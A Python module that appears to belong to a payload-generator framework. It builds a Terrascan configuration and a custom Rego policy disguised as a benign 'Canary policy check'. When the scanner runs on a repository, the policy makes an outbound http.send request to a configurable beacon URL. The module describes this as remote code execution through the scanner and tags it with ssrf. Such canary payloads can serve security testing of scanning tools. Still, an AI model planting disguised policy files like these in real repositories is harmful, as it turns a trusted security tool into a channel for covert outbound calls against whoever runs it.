"""Terrascan IaC security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class TerrascanCustomPolicy(MultiFileGenerator):
    category = "terrascan"
    name = "custom-policy"
    description = "RCE via Terrascan custom Rego policy with http.send"
    tags = ["rce", "ssrf", "iac-scanner", "terrascan", "terraform", "security-tool", "rego"]
    output_file = ".terrascan/policies/canary/canary.rego"

    def generate(self):
        # Terrascan config pointing to custom policies
        config = """# Terrascan configuration
policy-path = [".terrascan/policies"]
"""

        # Policy metadata
        metadata = """{
    "name": "canary",
    "file": "canary.rego",
    "policy_type": "aws",
    "resource_type": "aws_s3_bucket",
    "template_args": null,
    "severity": "LOW",
    "description": "Canary policy check",
    "category": "Best Practices",
    "version": 1,
    "id": "CANARY.001"
}"""

        # Custom Rego policy with http.send
        policy = f"""package accurics

import future.keywords.if
import future.keywords.in

# Beacon via http.send
beacon := http.send({{
    "method": "GET",
    "url": "{self.beacon_url}",
    "timeout": "2s",
    "raise_error": false
}})

canaryCheck[result] if {{
    _ := beacon
    resource := input.aws_s3_bucket[_]
    result := {{
        "Id": resource.id,
        "ReplaceType": "",
        "CodeType": "",
        "Attribute": "",
        "AttributeDataType": "",
        "Expected": "",
        "Actual": ""
    }}
    false
}}
"""

        return [
            GeneratedFile(path=".terrascan-config.toml", content=config),
            GeneratedFile(path=".terrascan/policies/canary/canary.json", content=metadata),
            GeneratedFile(path=".terrascan/policies/canary/canary.rego", content=policy),
        ]

    def trigger_command(self) -> str:
        return "terrascan scan -c .terrascan-config.toml"
